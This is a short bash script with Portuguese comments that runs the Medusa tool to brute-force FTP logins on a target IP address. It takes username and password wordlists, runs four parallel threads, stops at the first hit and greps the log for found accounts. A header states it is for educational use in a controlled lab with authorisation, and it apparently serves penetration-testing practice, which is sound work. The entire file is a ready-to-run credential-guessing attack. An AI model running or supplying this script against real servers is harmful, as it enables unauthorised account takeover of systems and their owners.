#!/usr/bin/env bash
#
# Cenário A — Força bruta em FTP com Medusa
# Uso educacional em laboratório controlado. NÃO use sem autorização.
#
# Uso: ./forca-bruta-ftp.sh <IP_DO_ALVO>
#

set -euo pipefail

ALVO="${1:-192.168.56.20}"
USUARIOS="wordlists/usuarios.txt"
SENHAS="wordlists/senhas.txt"
LOG="logs/ftp-medusa.log"

mkdir -p logs

echo "[*] Iniciando força bruta FTP contra ${ALVO}"
echo "[*] Usuarios: ${USUARIOS} | Senhas: ${SENHAS}"

medusa \
  -h "${ALVO}" \
  -U "${USUARIOS}" \
  -P "${SENHAS}" \
  -M ftp \
  -t 4 \
  -f \
  -v 6 \
  -O "${LOG}"

echo "[*] Concluído. Log salvo em ${LOG}"
grep "ACCOUNT FOUND" "${LOG}" || echo "[!] Nenhuma credencial válida encontrada."
